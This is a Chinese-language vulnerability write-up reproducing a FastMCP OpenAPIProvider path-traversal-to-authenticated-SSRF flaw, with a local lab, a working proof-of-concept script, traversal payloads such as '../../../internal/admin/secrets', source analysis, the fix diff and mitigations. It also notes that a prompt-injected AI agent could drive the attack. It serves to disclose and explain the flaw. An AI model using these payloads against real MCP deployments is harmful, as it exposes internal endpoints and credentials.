#  FastMCP OpenAPI 路径穿越到认证 SSRF 漏洞分析  
原创 whoami0002
                        whoami0002  SecurityPaper   2026-11-28 16:09  
  
本文复现并分析 FastMCP OpenAPIProvider 的一个路径穿越漏洞：它把 OpenAPI spec 里的接口自动变成 MCP 工具暴露给客户端，但拼后端 URL 时路径参数未做 URL 编码，又交给会解析 ../  
 的 urllib.parse.urljoin()  
。 MCP 客户端在一个本该是 user_id  
 的参数里塞 ../  
，就能逃出 spec 划定的接口范围，带着 provider 配好的鉴权头去请求后端任意路径——官方定性为认证上下文下的 SSRF。  
## 一、漏洞说明  
  
Advisory 链接：  
https://github.com/PrefectHQ/fastmcp/security/advisories/GHSA-vv7q-7jx5-f767[1]  
  
FastMCP 的 OpenAPIProvider  
 用来把一份 OpenAPI spec 里声明的后端接口，自动生成成一批 MCP 工具， 交给 MCP 客户端（通常是大模型 / Agent）调用。负责拼最终请求的是 RequestDirector  
 类。问题出在它的 _build_url()  
：当接口带路径参数（如 /api/v1/users/{user_id}  
）时，它把参数值**直接**  
替换进模板 字符串，不做任何 URL 编码，随后用 urllib.parse.urljoin()  
 解析出最终 URL。  
  
urljoin()  
 会把 ../  
 当成目录上跳。于是一个控制了路径参数的攻击者，可以用路径穿越逃出 spec 本该 限定的接口前缀，去请求后端上任意接口。由于这些请求携带的是 provider 为后端配置的鉴权头 （如 Authorization: Bearer ...  
），攻击者等于拿着服务端的凭据去敲 spec 里根本没暴露的内部接口—— 这就是认证上下文下的 SSRF。OpenAPIProvider 用"只暴露 spec 里那几个接口"来当安全边界，被一个 ../  
 彻底绕过。  
## 二、基本信息  
<table><thead><tr style="box-sizing: border-box;margin: 0px;padding: 0px;"><td style="box-sizing: border-box;margin: 0px;padding: 4px 8px;text-align: left;color: rgb(63, 63, 63);line-height: 1.5;font-size: 12.8px;font-family: Optima-Regular, Optima, PingFangSC-light, PingFangTC-light, &#34;PingFang SC&#34;, Cambria, Cochin, Georgia, Times, &#34;Times New Roman&#34;, serif;border: 1px solid rgb(223, 223, 223);"><section><span leaf="">公开时间</span></section></td><td style="box-sizing: border-box;margin: 0px;padding: 4px 8px;text-align: left;color: rgb(63, 63, 63);line-height: 1.5;font-size: 12.8px;font-family: Optima-Regular, Optima, PingFangSC-light, PingFangTC-light, &#34;PingFang SC&#34;, Cambria, Cochin, Georgia, Times, &#34;Times New Roman&#34;, serif;border: 1px solid rgb(223, 223, 223);"><section><span leaf="">2026-03-31</span></section></td></tr></thead><tbody><tr style="box-sizing: border-box;margin: 0px;padding: 0px;"><td style="box-sizing: border-box;margin: 0px;padding: 4px 8px;text-align: left;color: rgb(63, 63, 63);line-height: 1.5;font-size: 12.8px;font-family: Optima-Regular, Optima, PingFangSC-light, PingFangTC-light, &#34;PingFang SC&#34;, Cambria, Cochin, Georgia, Times, &#34;Times New Roman&#34;, serif;border: 1px solid rgb(223, 223, 223);"><section><span leaf="">编号</span></section></td><td style="box-sizing: border-box;margin: 0px;padding: 4px 8px;text-align: left;color: rgb(63, 63, 63);line-height: 1.5;font-size: 12.8px;font-family: Optima-Regular, Optima, PingFangSC-light, PingFangTC-light, &#34;PingFang SC&#34;, Cambria, Cochin, Georgia, Times, &#34;Times New Roman&#34;, serif;border: 1px solid rgb(223, 223, 223);"><section><span leaf="">GHSA-vv7q-7jx5-f767</span></section></td></tr><tr style="box-sizing: border-box;margin: 0px;padding: 0px;"><td style="box-sizing: border-box;margin: 0px;padding: 4px 8px;text-align: left;color: rgb(63, 63, 63);line-height: 1.5;font-size: 12.8px;font-family: Optima-Regular, Optima, PingFangSC-light, PingFangTC-light, &#34;PingFang SC&#34;, Cambria, Cochin, Georgia, Times, &#34;Times New Roman&#34;, serif;border: 1px solid rgb(223, 223, 223);"><section><span leaf="">威胁类型</span></section></td><td style="box-sizing: border-box;margin: 0px;padding: 4px 8px;text-align: left;color: rgb(63, 63, 63);line-height: 1.5;font-size: 12.8px;font-family: Optima-Regular, Optima, PingFangSC-light, PingFangTC-light, &#34;PingFang SC&#34;, Cambria, Cochin, Georgia, Times, &#34;Times New Roman&#34;, serif;border: 1px solid rgb(223, 223, 223);"><section><span leaf="">路径穿越 → 认证 SSRF（CWE-918）</span></section></td></tr><tr style="box-sizing: border-box;margin: 0px;padding: 0px;"><td style="box-sizing: border-box;margin: 0px;padding: 4px 8px;text-align: left;color: rgb(63, 63, 63);line-height: 1.5;font-size: 12.8px;font-family: Optima-Regular, Optima, PingFangSC-light, PingFangTC-light, &#34;PingFang SC&#34;, Cambria, Cochin, Georgia, Times, &#34;Times New Roman&#34;, serif;border: 1px solid rgb(223, 223, 223);"><section><span leaf="">严重度</span></section></td><td style="box-sizing: border-box;margin: 0px;padding: 4px 8px;text-align: left;color: rgb(63, 63, 63);line-height: 1.5;font-size: 12.8px;font-family: Optima-Regular, Optima, PingFangSC-light, PingFangTC-light, &#34;PingFang SC&#34;, Cambria, Cochin, Georgia, Times, &#34;Times New Roman&#34;, serif;border: 1px solid rgb(223, 223, 223);"><section><span leaf="">High</span></section></td></tr><tr style="box-sizing: border-box;margin: 0px;padding: 0px;"><td style="box-sizing: border-box;margin: 0px;padding: 4px 8px;text-align: left;color: rgb(63, 63, 63);line-height: 1.5;font-size: 12.8px;font-family: Optima-Regular, Optima, PingFangSC-light, PingFangTC-light, &#34;PingFang SC&#34;, Cambria, Cochin, Georgia, Times, &#34;Times New Roman&#34;, serif;border: 1px solid rgb(223, 223, 223);"><section><span leaf="">利用条件</span></section></td><td style="box-sizing: border-box;margin: 0px;padding: 4px 8px;text-align: left;color: rgb(63, 63, 63);line-height: 1.5;font-size: 12.8px;font-family: Optima-Regular, Optima, PingFangSC-light, PingFangTC-light, &#34;PingFang SC&#34;, Cambria, Cochin, Georgia, Times, &#34;Times New Roman&#34;, serif;border: 1px solid rgb(223, 223, 223);"><section><span leaf="">能驱动 OpenAPI 生成的 MCP 工具调用、控制路径参数</span></section></td></tr></tbody></table>## 三、受影响版本  
  
fastmcp < 3.2.0  
，3.2.0  
 修复。任何用 OpenAPIProvider  
 / FastMCP.from_openapi()  
 把带路径参数的 后端接口暴露成 MCP 工具的部署都在范围内。  
## 四、影响组件  
  
FastMCP（PrefectHQ/fastmcp）是目前使用最广的 MCP（Model Context Protocol）Python 框架之一，from_openapi  
 是它把现成 REST 后端一键接入 MCP 的常用能力。MCP 则是连接大模型 / Agent 与外部工具、数据源的协议， "把后端接口自动变成工具"正是 Agent 时代很常见的接入方式，这也让这类自动封装的信任边界问题影响面 不小。  
## 五、利用条件  
  
1.  
服务端用 OpenAPIProvider  
 / FastMCP.from_openapi()  
 暴露了**带路径参数**  
的接口（/x/{id}  
 形式）；  
2.  
fastmcp 版本 < 3.2.0  
；  
3.  
攻击者能驱动这个 MCP 工具的调用——可以是直接连 MCP 服务端的客户端，也可以是一个被提示词注入 带偏的大模型 / Agent；  
4.  
provider 配置了对后端的鉴权（穿越后的请求会继承这份凭据，危害才完整）；  
5.  
后端上存在 spec 之外、值得一打的接口（内部管理、凭据、可写操作等）。  
## 六、环境搭建  
### 1、环境拓扑  
```
本机 127.0.0.1
├── 后端服务 backend.py   (uvicorn, 127.0.0.1:8930)
│     ├── GET /api/v1/users/{user_id}     对外接口（会写进 OpenAPI spec）
│     └── GET /internal/admin/secrets     内部接口（不在 spec，需 Bearer 凭据）
└── attack.py             FastMCP.from_openapi(仅声明 users 接口) + MCP 客户端
      └── 出站 httpx 客户端带 Authorization: Bearer svc-internal-token
```  
### 2、建两个隔离 venv（漏洞版 / 修复版）  
  
库类漏洞用 venv 锁版本最轻、最稳：  
```
python3 -m venv .venv-vuln
. .venv-vuln/bin/activate && pip install "fastmcp==3.1.0" fastapi uvicorn && deactivate

python3 -m venv .venv-fixed
. .venv-fixed/bin/activate && pip install "fastmcp==3.2.0" fastapi uvicorn && deactivate
```  
  
![img](https://mmbiz.qpic.cn/sz_mmbiz_png/eMTyD09PvaYVLbs4hYgA72MOo0asomCic93mkTTrMiblr0VXywGvKsRUYonmqwdTheOHzMYxZWCkzE6GZYIQIxWjiboPstnUIWsaAibvg5mTyMA/640?wx_fmt=png&from=appmsg "null")  
### 3、后端服务 backend.py  
  
一个对外接口、一个带凭据的内部接口，模拟真实后端：  
```
from fastapi import FastAPI, Header, HTTPException
import uvicorn

app = FastAPI()
ADMIN_TOKEN = "Bearer svc-internal-token"   # MCP provider 配给后端的凭据

@app.get("/api/v1/users/{user_id}")
def get_user(user_id: str):
    return {"endpoint": "public", "user_id": user_id}

@app.get("/internal/admin/secrets")
def admin_secrets(authorization: str = Header(default="")):
    if authorization != ADMIN_TOKEN:
        raise HTTPException(status_code=401, detail="unauthorized")
    return {"endpoint": "INTERNAL-ADMIN", "db_password": "p@ss", "api_keys": ["sk-xxx"]}

if __name__ == "__main__":
    uvicorn.run(app, host="127.0.0.1", port=8930, log_level="warning")
```  
### 4、MCP 服务端 + 客户端 attack.py  
  
关键点：OpenAPI spec 里**只声明了对外的**/api/v1/users/{user_id}  
，内部接口不在其中；provider 的 出站客户端带着后端凭据。  
```
import asyncio, httpx, fastmcp
from fastmcp import FastMCP, Client

BACKEND = "http://127.0.0.1:8930"
ADMIN_TOKEN = "Bearer svc-internal-token"

OPENAPI = {
    "openapi": "3.1.0", "info": {"title": "user-service", "version": "1.0"},
    "paths": {"/api/v1/users/{user_id}": {"get": {
        "operationId": "get_user",
        "parameters": [{"name": "user_id", "in": "path",
                        "required": True, "schema": {"type": "string"}}],
        "responses": {"200": {"description": "ok"}}}}},
}

async def main():
    client = httpx.AsyncClient(base_url=BACKEND, headers={"Authorization": ADMIN_TOKEN})
    mcp = FastMCP.from_openapi(openapi_spec=OPENAPI, client=client)
    async with Client(mcp) as c:
        for label, val in [("正常调用", "42"),
                           ("穿越", "../../../internal/admin/secrets")]:
            res = await c.call_tool("get_user", {"user_id": val})
            print(label, val, "->", res.data)
    await client.aclose()

asyncio.run(main())
```  
### 5、启动后端并验证  
```
. .venv-vuln/bin/activate && python3 backend.py &   # 后台起后端
sleep 2
curl -s http://127.0.0.1:8930/api/v1/users/42
curl -s -o /dev/null -w "%{http_code}\n" http://127.0.0.1:8930/internal/admin/secrets      # 无凭据
curl -s -H "Authorization: Bearer svc-internal-token" http://127.0.0.1:8930/internal/admin/secrets
```  
  
![img](https://mmbiz.qpic.cn/mmbiz_png/eMTyD09Pvab2PzbNwgx7R2By1hkBZInfP4s51YjKK62d8EUjbAN3m5stugm2sEw9ZzQ1PcG386xh3JSP3RarEibHibXrr2tg2XbA4r1BzCn84/640?wx_fmt=png&from=appmsg "null")  
  
输出：  
```
{"endpoint":"public","user_id":"42"}
401
{"endpoint":"INTERNAL-ADMIN","db_password":"p@ss","api_keys":["sk-xxx"]}
```  
  
对外接口正常；内部接口没凭据是 401，带对凭据能拿到敏感数据。环境就绪。  
## 七、漏洞复现  
### 1、漏洞版 3.1.0  
  
后端跑着，在 .venv-vuln  
 里执行 attack.py  
：  
  
![img](https://mmbiz.qpic.cn/mmbiz_png/eMTyD09PvaYQjVLAbhvy47L7ibvYnSW10iaKjbAx8icxTiaq2ia3qQHtia2OwWAODiaVppY1vaFCics5BAw1BgEexQfnFjygVEwrjzMRk2vHvu6FP0A/640?wx_fmt=png&from=appmsg "null")  
  
正常参数只能摸到对外的 users 接口。而一个 user_id='../../../internal/admin/secrets'  
，就让服务端 带着 Authorization: Bearer svc-internal-token  
 去请求了 spec 里根本没暴露的 /internal/admin/secrets  
， 把数据库密码、API key 原样拿了回来。  
### 2、修复版 3.2.0 对比  
  
同样的后端、同样的 attack.py  
，只换到 .venv-fixed  
：  
  
![img](https://mmbiz.qpic.cn/sz_mmbiz_png/eMTyD09PvaanbIyPbHwkRRCCcztJsDVR0mdnibbwV982BPOO5Vd85beYWhX69ZV5s0woZLI6wnANCMXp62g71Rwkuu09rx2AAemVskHjmOGc/640?wx_fmt=png&from=appmsg "null")  
  
穿越被挡下：../  
 被编码，请求老实落在 /api/v1/users/%2E%2E%2F...  
，后端没有这个路径，返回 404。  
## 八、漏洞分析  
### 1、拼 URL 的地方  
  
漏洞代码在 fastmcp/utilities/openapi/director.py  
（3.1.0）：  
```
  4  from urllib.parse import urljoin
...
194  def _build_url(
195      self, path_template: str, path_params: dict[str, Any], base_url: str
196  ) -> str:
...
209      url_path = path_template
210      for param_name, param_value in path_params.items():
211          placeholder = f"{{{param_name}}}"
212          if placeholder in url_path:
213              url_path = url_path.replace(placeholder, str(param_value))   # 直接替换，不编码
214
215      # Combine with base URL
216      return urljoin(base_url.rstrip("/") + "/", url_path.lstrip("/"))
```  
  
![img](https://mmbiz.qpic.cn/mmbiz_png/eMTyD09PvaaFo9t92U6wON4HibOXoZQduqdZ9AVnxVZ5dwy5POVITeSTEBJq0SVibNV7gT8DCEtgE01WPGRpYKJ417V8nKe6BLgXGQKsUVBrg/640?wx_fmt=png&from=appmsg "null")  
  
第 213 行 str(param_value)  
 原样替换进模板，/  
、.  
、?  
 这些对 URL 有特殊含义的字符全被当普通 文本塞进去。第 216 行把结果交给 urljoin  
。  
### 2、为什么 urljoin 会穿  
  
urljoin  
 的语义是"把右边当相对引用，在 base 上解析"，相对引用里的 ../  
 就是上跳一级。单独把这一步 拎出来算给自己看，用真实的 _build_url  
（它不依赖实例状态，object.__new__  
 构造即可）：  
```
from fastmcp.utilities.openapi.director import RequestDirector
d = object.__new__(RequestDirector)
base = "http://127.0.0.1:8930/"
tmpl = "/api/v1/users/{user_id}"
for v in ("42", "../../../internal/admin/secrets"):
    print(v, "->", d._build_url(tmpl, {"user_id": v}, base))
```  
  
![img](https://mmbiz.qpic.cn/sz_mmbiz_png/eMTyD09PvaZW4ibJM7zVpppmcnL4IkPvXsiaqj3YrXPQu9zaCzoEscWEBUibAJ0cAUkeVsDTXLb7bIQAeUTKOgTsU87tHrIacBZoibICCLicnyfA/640?wx_fmt=png&from=appmsg "null")  
  
/api/v1/users/../../../internal/admin/secrets  
 被 urljoin  
 从 users/  
 依次上跳 users  
、v1  
、api  
 三级到 host 根，再进 internal/admin/secrets  
，于是逃出了整个 /api/v1/  
 前缀。穿越爬几级，取决于 模板里参数前有几段路径。  
  
![img](https://mmbiz.qpic.cn/mmbiz_png/eMTyD09Pvabpy1PicwkBdqgmsfHLuP2hpAWLiaIwrySnApbRKOyoBvP510x9QeicoyypNMI2wibB25iaczfcaejt99ibPSPVZQdzc5xqSQw9pddbQ/640?wx_fmt=png&from=appmsg "null")  
### 3、拼出来的 URL 直接发出去  
  
确认这个字符串不是算完就扔，director.py  
 的 build_request  
 里：  
  
![img](https://mmbiz.qpic.cn/sz_mmbiz_png/eMTyD09PvaZmr2iapyLIpQsoGkeUntZYAnbtqJuW7xco6oklztgZHfwO7OJ9r87JLNeMO2V5qx1r3k40FLr9HF7ulicibiaLlKlibTFwnI7Giczxs/640?wx_fmt=png&from=appmsg "null")  
  
第 54 行拼出 URL，第 71–73 行直接拿它构造 httpx.Request  
，中间没有再做规范化或校验。第七节那次打到 /internal/admin/secrets  
 的真实出站请求，就是从这里发出去的。  
### 4、根因  
  
一句话：**路径参数未编码直接拼进模板（director.py:213），又用了会解析**../**的**urljoin  
** ****（director.py:216），两步一凑，MCP 客户端就能用一个**../**逃出 spec 划定的接口范围。**  
 OpenAPIProvider 想用"只暴露 spec 里的接口"当白名单，这个白名单因此作废。  
### 5、调用链  
```
MCP 客户端 call_tool("get_user", {user_id: "../../../internal/admin/secrets"})
  -> OpenAPIProvider 工具执行
     -> RequestDirector.build_request()
        -> _build_url()            # 参数未编码拼模板
           -> urljoin()            # 把 ../ 当目录上跳 -> 逃出前缀
        -> httpx.Request(url=...)  # 带着 provider 的鉴权头
     -> 真实 HTTP 打到后端 /internal/admin/secrets
```  
### 6、参数不在末尾时：用 ? 吞掉模板剩余部分  
  
如果路径参数不在模板末尾，比如 /api/v1/users/{id}/profile  
，穿越之后模板尾部的 /profile  
 还挂着。 官方 PoC 的办法是在载荷末尾加个 ?  
，把后面的内容挤进 query：  
```
template = /api/v1/users/{id}/profile
id       = ../../../admin/delete-all?
结果     = https://internal-api.svc/admin/delete-all?/profile
```  
  
实测拼出来就是 .../admin/delete-all?/profile  
，/profile  
 被 ?  
 变成查询串的一部分，攻击者仍然 干净地到达 /admin/delete-all  
。  
### 7、攻击面边界（别吹大）  
  
urljoin  
 的右边会先 lstrip('/')  
，所以想用 //evil.com  
 换主机是不行的，最终请求仍然打在配置的 后端 host 上。真正的危害是：在**同一个后端**  
上，MCP 客户端能摸到 spec 之外的任意路径，而且带着 provider 的凭据。后端的内部管理接口、返回凭据的接口、能改数据的接口，都落在这个被放大的攻击面里。 第七节里拿到 db_password  
 / api_key  
 就是这个意思。  
### 8、修复分析  
  
3.2.0 改了替换那一步，先编码再拼（director.py  
）：  
  
![img](https://mmbiz.qpic.cn/mmbiz_png/eMTyD09PvaZGiccAcayFT1vaS8uow4fp9TWTnBMknGZXmgLeKEAqBA3JsvnOibPHF18o2HzFFabUbM5b0qrpfpic3lNTZOL0Kic9ZKeL8waBrdU/640?wx_fmt=png&from=appmsg "null")  
```
-            url_path = url_path.replace(placeholder, str(param_value))
+            safe_value = quote(str(param_value), safe="").replace(".", "%2E")
+            url_path = url_path.replace(placeholder, safe_value)
```  
  
quote(..., safe="")  
 把包括 /  
 在内的所有特殊字符都编码，/  
 变 %2F  
。斜杠一没，..%2F..  
 在 urljoin  
 看来就是一个普通路径段，不再是目录上跳。  
  
有个细节值得单独说。官方 advisory 给的"建议修复"只写了 quote(str(param_value), safe="")  
，没有后面 那个 .replace(".", "%2E")  
；但实际发布的 3.2.0 多加了把 .  
 编码成 %2E  
。我验证了下这多出来的一步 有没有必要：  
```
from urllib.parse import urljoin, quote
base, v = "https://internal-api.svc/", "../../admin/keys"
only_quote = quote(v, safe="")                          # advisory 建议写法
print(urljoin(base, ("/api/v1/users/" + only_quote).lstrip("/")))
```  
  
![img](https://mmbiz.qpic.cn/sz_mmbiz_png/eMTyD09Pvabzsffw5libibGxBOomJWBibfJOv0hddRwibNS6vPHeV7dicwXVu14cUIiaTicDsvTjOib9qR6VjmkZ3zue9ybSsDMeCQlYsgem8aQpl6Y/640?wx_fmt=png&from=appmsg "null")  
  
可以看到，光 quote(safe="")  
 其实就够了：斜杠一旦变 %2F  
，..  
 之间没有真正的分隔符，urljoin  
 不会再把它当目录跳。发布版额外编码 .  
 更像一层加固——多挡一类边角情况，谈不上必需，但也没坏处。 修这类问题，关键是把分隔符 /  
 编码掉，而不是盯着 .  
 过滤。  
### 9、举一反三  
  
凡是"模板 + 用户输入拼 URL / 拼路径"的地方，用户那部分一定要按所在位置编码：拼进 path 用 quote(safe="")  
，别指望后面的 urljoin  
、os.path.join  
 帮你兜底，它们只会忠实地解析 ../  
。审计 MCP / 自动接口代理这类东西时，重点盯参数从入口到最终请求 / 文件操作之间有没有编码和校验，像这里 直接 str()  
 拼进去的，基本就是信号。放在 Agent 场景下更要警惕：驱动工具调用的往往是大模型，参数 可能来自不可信的对话内容或被注入的上下文，等于把"请求打到后端哪个路径"交给了一个容易被带偏的东西。  
## 九、修复措施  
### 1、安全更新  
  
升级到 fastmcp >= 3.2.0  
：  
```
pip install -U "fastmcp>=3.2.0"
```  
### 2、临时缓解  
  
1.  
暂时不用 from_openapi  
 暴露**带路径参数**  
的接口，或只暴露无路径参数的接口；  
2.  
在 provider 的 httpx 客户端上挂一层出站校验（event hook），拒绝解析后越出 base path 前缀的请求；  
3.  
给后端按最小权限发凭据，别让一个 /users/{id}  
 工具的 token 同时能敲 /internal  
、/admin  
；  
4.  
对 MCP 服务端本身做好认证与访问控制，别让任意客户端都能随意驱动工具。  
## 参考  
  
•  
GitHub Advisory（GHSA-vv7q-7jx5-f767）：  
https://github.com/PrefectHQ/fastmcp/security/advisories/GHSA-vv7q-7jx5-f767[2]  
•  
项目仓库：  
https://github.com/PrefectHQ/fastmcp[3]  
•  
源码 director.py  
：  
https://github.com/PrefectHQ/fastmcp/blob/main/src/fastmcp/utilities/openapi/director.py[4]  
•urllib.parse.urljoin  
 文档：  
https://docs.python.org/3/library/urllib.parse.html[#urllib]()  
.parse.urljoin[5]  
•  
MCP 协议：  
https://modelcontextprotocol.io/[6]  
### References  
  
[1]  
: https://github.com/PrefectHQ/fastmcp/security/advisories/GHSA-vv7q-7jx5-f767  
[2]  
: https://github.com/PrefectHQ/fastmcp/security/advisories/GHSA-vv7q-7jx5-f767  
[3]  
: https://github.com/PrefectHQ/fastmcp  
[4]  
: https://github.com/PrefectHQ/fastmcp/blob/main/src/fastmcp/utilities/openapi/director.py  
[5]  
: https://docs.python.org/3/library/urllib.parse.html#urllib.parse.urljoin  
[6]  
: https://modelcontextprotocol.io/  
  
  
